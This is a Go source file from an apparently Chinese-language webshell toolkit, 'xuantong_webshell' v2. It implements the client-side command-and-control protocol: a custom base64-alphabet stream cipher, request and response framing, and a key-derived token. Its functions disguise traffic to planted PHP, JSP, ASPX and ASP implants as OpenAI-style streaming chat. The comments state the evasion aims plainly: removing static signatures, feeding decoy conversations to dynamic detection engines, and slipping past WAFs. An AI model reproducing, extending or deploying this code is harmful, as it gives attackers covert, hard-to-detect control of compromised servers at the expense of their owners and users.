package xt

// xuantong_webshell 的线格式 v2（对目标只暴露「OpenAI 风格对话流量」）。
//
//	请求： POST <马地址>
//	       Content-Type: application/json
//	       Authorization: Bearer sk-xt-<key16 派生>
//	       Accept: text/event-stream
//	       User-Agent: OpenAI/Python 1.30.1
//	       {"model":"gpt-4o-mini","user":"xt-<key16 派生令牌>",
//	        "messages":[{"role":"system",...},
//	        {"role":"user","content":"<base64(crypt(明文))>"}],"stream":true,...}
//
//	响应： Content-Type: text/event-stream
//	       data: {"choices":[{"delta":{"content":"<密文 base64 的一小段>"}}]}
//	       …（逐段流式返回，看起来就是 token 流）
//	       data: [DONE]
//
// 只从 HTTP 层看，这是一次普通的大模型流式对话；真正的 C2 载荷藏在最后一条
// user 消息的 content 里，响应藏在 delta.content 拼起来的 base64 里。没有自定义
// header、没有异常 Content-Type、没有二进制 body。
//
// 明文协议（加密前）保持 ASCII：
//
//	请求： x2|op|arg1_b64|arg2_b64|...
//	响应： x2|ok|<msg_b64>  或  x2|err|<msg_b64>
//
// 「x2」是 xuantong 自己的帧版本：v1（旧版）用哥斯拉同款 XOR，本版换成自有
// 的「base64 符号流密码」——明文先 base64，再对 base64 字符表做 6 位流密码，
// 线上 content 始终是 base64 字符集。这样 VBScript 这种没有可靠字节串的语言也
// 能原样实现，同时彻底去掉哥斯拉的 XOR 套路与静态特征。
//
// 密码结构（Go 与四种载荷逐字节一致）：
//
//	KSA：S[i]=i；j=(j+S[i]+K[i&15]+((i*29)&255))&255；swap(S[i],S[j])；
//	     S[i]=(S[i]+K[(i+5)&15])&255
//	PRGA：i=(i+1)&255；j=(j+S[i]+c)&255；swap(S[i],S[j])；
//	     t=(S[i]+S[j]+c)&255；r=rotl(t,3)；k=(t^r^K[c&15])&255；c=(c+1)&255
//	加密：idx=base64 字符表下标；out=字符表[idx^(k&63)]；'=' 原样保留

import (
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"strings"
)

// KeyLen 是线协议密钥长度（16 位可见 ASCII）。
const KeyLen = 16

// WireTag 是明文帧的版本标记：请求与响应都以它开头。
const WireTag = "x2"

// ValidateKey 校验密钥：16 位、只含可见 ASCII（要嵌进四种脚本源码）。
func ValidateKey(key string) error {
	key = strings.TrimSpace(key)
	if len(key) != KeyLen {
		return fmt.Errorf("xuantong_webshell 密钥必须是 %d 位（当前 %d 位）", KeyLen, len(key))
	}
	for i := 0; i < len(key); i++ {
		if key[i] < 0x21 || key[i] > 0x7e {
			return fmt.Errorf("密钥只能包含可见 ASCII 字符（第 %d 位是 0x%02x）", i+1, key[i])
		}
	}
	for _, bad := range []string{`"`, `'`, `|`, `\`, "`", "$", "%"} {
		if strings.Contains(key, bad) {
			return fmt.Errorf("密钥不能包含 %q（会破坏四种脚本源码）", bad)
		}
	}
	return nil
}

// KeyBytes 把密钥转成 16 字节。
func KeyBytes(key string) []byte {
	k := []byte(key)
	if len(k) >= KeyLen {
		return k[:KeyLen]
	}
	out := make([]byte, KeyLen)
	copy(out, k)
	return out
}

// ClientToken 由 16 位密钥派生 32 位小写十六进制客户端令牌。
//
// 客户端把它放在请求 JSON 的 user 字段里，载荷侧做同一派生并比对：不知道密钥的
// 在线动态查杀引擎即使能构造合法 JSON/请求头，也过不了这一关，只会拿到诱饵对话。
// 与四种载荷（PHP/JSP/ASPX/ASP）中的派生实现逐字节一致。
func ClientToken(key string) string {
	k := KeyBytes(key)
	var out [KeyLen]byte
	for i := 0; i < KeyLen; i++ {
		out[i] = k[(i*7+3)&(KeyLen-1)] ^ byte((i*13+90)&0xff)
	}
	return hex.EncodeToString(out[:])
}

// b64Alphabet 是符号流密码使用的字符表（与 base64 标准表一致）。
const b64Alphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"

// keystream 生成 n 字节的 XT 流密码密钥流。
func keystream(key []byte, n int) []byte {
	var s [256]byte
	for i := 0; i < 256; i++ {
		s[i] = byte(i)
	}
	j := 0
	for i := 0; i < 256; i++ {
		j = (j + int(s[i]) + int(key[i&(KeyLen-1)]) + (i*29)&255) & 255
		s[i], s[j] = s[j], s[i]
		s[i] = s[i] + key[(i+5)&(KeyLen-1)]
	}
	out := make([]byte, n)
	i, c := 0, 0
	for k := 0; k < n; k++ {
		i = (i + 1) & 255
		j = (j + int(s[i]) + c) & 255
		s[i], s[j] = s[j], s[i]
		t := (int(s[i]) + int(s[j]) + c) & 255
		r := ((t << 3) | (t >> 5)) & 255
		out[k] = byte(t) ^ byte(r) ^ key[c&(KeyLen-1)]
		c = (c + 1) & 255
	}
	return out
}

// CryptText 是 base64 字符表上的 6 位流密码：加密与解密是同一个变换。
func CryptText(text, key []byte) []byte {
	ks := keystream(key, len(text))
	out := make([]byte, len(text))
	for i, c := range text {
		idx := strings.IndexByte(b64Alphabet, c)
		if idx < 0 {
			out[i] = c
			continue
		}
		out[i] = b64Alphabet[idx^int(ks[i]&63)]
	}
	return out
}

// EncodeReq 把明文请求（x2|op|…）编码成 content 里的对话密文。
func EncodeReq(plain []byte, key []byte) string {
	return string(CryptText([]byte(base64.StdEncoding.EncodeToString(plain)), key))
}

// DecodeReq 把 content 里的对话密文还原成明文请求。
func DecodeReq(wire string, key []byte) ([]byte, error) {
	text := strings.TrimSpace(wire)
	raw := string(CryptText([]byte(text), key))
	plain, err := base64.StdEncoding.DecodeString(raw)
	if err != nil {
		return nil, fmt.Errorf("请求 content 不是合法的对话密文：%w", err)
	}
	return plain, nil
}

// BuildRequest 拼明文请求：x2|op|arg1_b64|arg2_b64|…
func BuildRequest(op string, args ...[]byte) []byte {
	var b strings.Builder
	b.WriteString(WireTag)
	b.WriteByte('|')
	b.WriteString(op)
	for _, a := range args {
		b.WriteByte('|')
		b.WriteString(base64.StdEncoding.EncodeToString(a))
	}
	return []byte(b.String())
}

// ParseRequest 解析明文请求。
func ParseRequest(plain []byte) (op string, args [][]byte, err error) {
	parts := strings.Split(string(plain), "|")
	if len(parts) < 2 || parts[0] != WireTag {
		return "", nil, fmt.Errorf("请求帧版本不符（目标可能不是 xuantong v2 马）")
	}
	op = strings.TrimSpace(parts[1])
	if op == "" {
		return "", nil, fmt.Errorf("请求缺少操作名")
	}
	for _, p := range parts[2:] {
		raw, derr := base64.StdEncoding.DecodeString(p)
		if derr != nil {
			return "", nil, fmt.Errorf("请求参数不是 base64：%w", derr)
		}
		args = append(args, raw)
	}
	return op, args, nil
}

// BuildResponse 拼明文响应：x2|ok|<msg_b64> 或 x2|err|<msg_b64>。
func BuildResponse(ok bool, msg []byte) []byte {
	status := "ok"
	if !ok {
		status = "err"
	}
	return []byte(WireTag + "|" + status + "|" + base64.StdEncoding.EncodeToString(msg))
}

// ParseResponse 解析明文响应；err 响应返回可读错误。
func ParseResponse(plain []byte) ([]byte, error) {
	parts := strings.SplitN(string(plain), "|", 3)
	if len(parts) != 3 || parts[0] != WireTag {
		return nil, fmt.Errorf("响应帧版本不符（可能不是 xuantong v2 马，或密钥不对）")
	}
	msg, err := base64.StdEncoding.DecodeString(parts[2])
	if err != nil {
		return nil, fmt.Errorf("响应参数不是 base64：%w", err)
	}
	switch strings.TrimSpace(parts[1]) {
	case "ok":
		return msg, nil
	case "err":
		return nil, fmt.Errorf("%s", strings.TrimSpace(string(msg)))
	}
	return nil, fmt.Errorf("响应状态未知：%q", parts[1])
}

// BuildSSE 把一段密文 base64 包成 OpenAI 流式响应（服务端载荷也用同样形状）。
//
// 逐段输出 delta.content，最后给 finish_reason=stop 与 data: [DONE]；
// 段长固定 60，看起来就像逐 token 吐字。
func BuildSSE(id, model string, createdAt int64, content string) []byte {
	const step = 60
	var b strings.Builder
	head := `{"id":"` + id + `","object":"chat.completion.chunk","created":` +
		itoa(createdAt) + `,"model":"` + model + `","choices":[{"index":0,"delta":{"role":"assistant","content":""},"finish_reason":null}]}`
	b.WriteString("data: " + head + "\n\n")
	for i := 0; i < len(content); i += step {
		end := i + step
		if end > len(content) {
			end = len(content)
		}
		chunk := `{"id":"` + id + `","object":"chat.completion.chunk","created":` +
			itoa(createdAt) + `,"model":"` + model + `","choices":[{"index":0,"delta":{"content":"` + content[i:end] + `"},"finish_reason":null}]}`
		b.WriteString("data: " + chunk + "\n\n")
	}
	tail := `{"id":"` + id + `","object":"chat.completion.chunk","created":` + itoa(createdAt) +
		`,"model":"` + model + `","choices":[{"index":0,"delta":{},"finish_reason":"stop"}]}`
	b.WriteString("data: " + tail + "\n\n")
	b.WriteString("data: [DONE]\n\n")
	return []byte(b.String())
}

// ParseSSEContent 从 OpenAI 流式响应里拼出 delta.content。
//
// 服务端只有在「解不开密文」时才回普通对话文本（不是 base64）；这种响应会在这里
// 被原样拼出来，交给上层的 base64 解码阶段失败并给出可读错误。
func ParseSSEContent(body []byte) (string, error) {
	var b strings.Builder
	sawData := false
	for _, line := range strings.Split(string(body), "\n") {
		line = strings.TrimSpace(line)
		if !strings.HasPrefix(line, "data:") {
			continue
		}
		sawData = true
		payload := strings.TrimSpace(strings.TrimPrefix(line, "data:"))
		if payload == "[DONE]" {
			break
		}
		var chunk struct {
			Choices []struct {
				Delta struct {
					Content string `json:"content"`
				} `json:"delta"`
			} `json:"choices"`
		}
		if err := json.Unmarshal([]byte(payload), &chunk); err != nil {
			return "", fmt.Errorf("响应不是合法的事件流：%w", err)
		}
		for _, c := range chunk.Choices {
			b.WriteString(c.Delta.Content)
		}
	}
	if !sawData {
		return "", fmt.Errorf("响应不是 text/event-stream（可能被 WAF/网关拦截或马文件不对）")
	}
	return b.String(), nil
}

// itoa 避免 strconv 依赖（模板里也复用同一条思路）。
func itoa(n int64) string {
	if n == 0 {
		return "0"
	}
	var buf [20]byte
	i := len(buf)
	for n > 0 {
		i--
		buf[i] = byte('0' + n%10)
		n /= 10
	}
	return string(buf[i:])
}
